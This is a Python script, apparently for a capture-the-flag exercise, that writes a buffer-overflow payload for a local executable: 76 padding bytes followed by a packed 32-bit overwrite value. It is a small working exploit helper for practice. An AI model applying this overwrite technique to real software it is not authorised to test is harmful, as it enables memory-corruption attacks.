#!/usr/bin/env python3
"""Generate a payload for the supplied local CTF executable only."""
import argparse
import struct
import sys

def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--offset", type=int, default=76)
    parser.add_argument("--value", type=lambda x: int(x, 0), default=1337)
    parser.add_argument("--output")
    args = parser.parse_args()
    if args.offset < 0:
        parser.error("--offset must be non-negative")
    if not 0 <= args.value <= 0xFFFFFFFF:
        parser.error("--value must fit in an unsigned 32-bit integer")
    payload = b"A" * args.offset + struct.pack("<I", args.value) + b"\n"
    if args.output:
        with open(args.output, "wb") as handle:
            handle.write(payload)
    else:
        sys.stdout.buffer.write(payload)

if __name__ == "__main__":
    main()
